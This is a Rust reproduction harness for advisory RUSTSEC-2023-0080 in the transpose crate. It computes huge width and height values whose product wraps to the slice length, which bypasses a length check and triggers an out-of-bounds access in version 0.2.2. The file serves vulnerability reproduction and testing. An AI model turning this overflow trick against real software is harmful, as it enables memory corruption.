//! RUSTSEC-2023-0080 reproduction harness (safe code only).
//!
//! The vulnerable length check `input_width * input_height == output.len()`
//! uses a raw multiply. In release mode the product wraps, so two huge
//! dimensions can wrap back to the small real slice length and bypass the
//! check. The subsequent `transpose_small` uses `get_unchecked(_mut)` with
//! indices derived from those huge dimensions and performs an OOB access.
//!
//! 0.2.2 (release): assert bypassed -> Miri out-of-bounds UB.
//! 0.2.3 (release): `checked_mul` returns None -> safe assert panic, no UB.
//! Debug builds: plain `*` panics on overflow before any unsafe code.
#![forbid(unsafe_code)]

use transpose::transpose;

/// Modular inverse of an odd `a` modulo 2^64, via six Newton iterations
/// (each doubles the number of correct low bits; arithmetic wraps mod 2^64).
fn inv_mod2_64(a: u64) -> u64 {
    assert!(a % 2 == 1, "modulus is a power of two; a must be odd");
    let mut x = 1u64;
    for _ in 0..6 {
        x = x.wrapping_mul(2u64.wrapping_sub(a.wrapping_mul(x)));
    }
    x
}

fn main() {
    // width = 2^64 - 59 (odd, so it has an inverse modulo 2^64).
    let width: usize = (u64::MAX - 58) as usize;
    // height chosen so that width * height ≡ 9 (mod 2^64): the wrapped
    // product equals the length of our 9-element slices.
    let height: usize = (9u64.wrapping_mul(inv_mod2_64(width as u64))) as usize;

    // Self-check the modular identity with native wrapping arithmetic.
    assert_eq!((width as u64).wrapping_mul(height as u64), 9,
               "dimension product must wrap to 9");

    let input: Vec<u64> = (0..9u64).collect();
    let mut output = vec![0u64; 9];
    transpose(&input, &mut output, width, height);
}
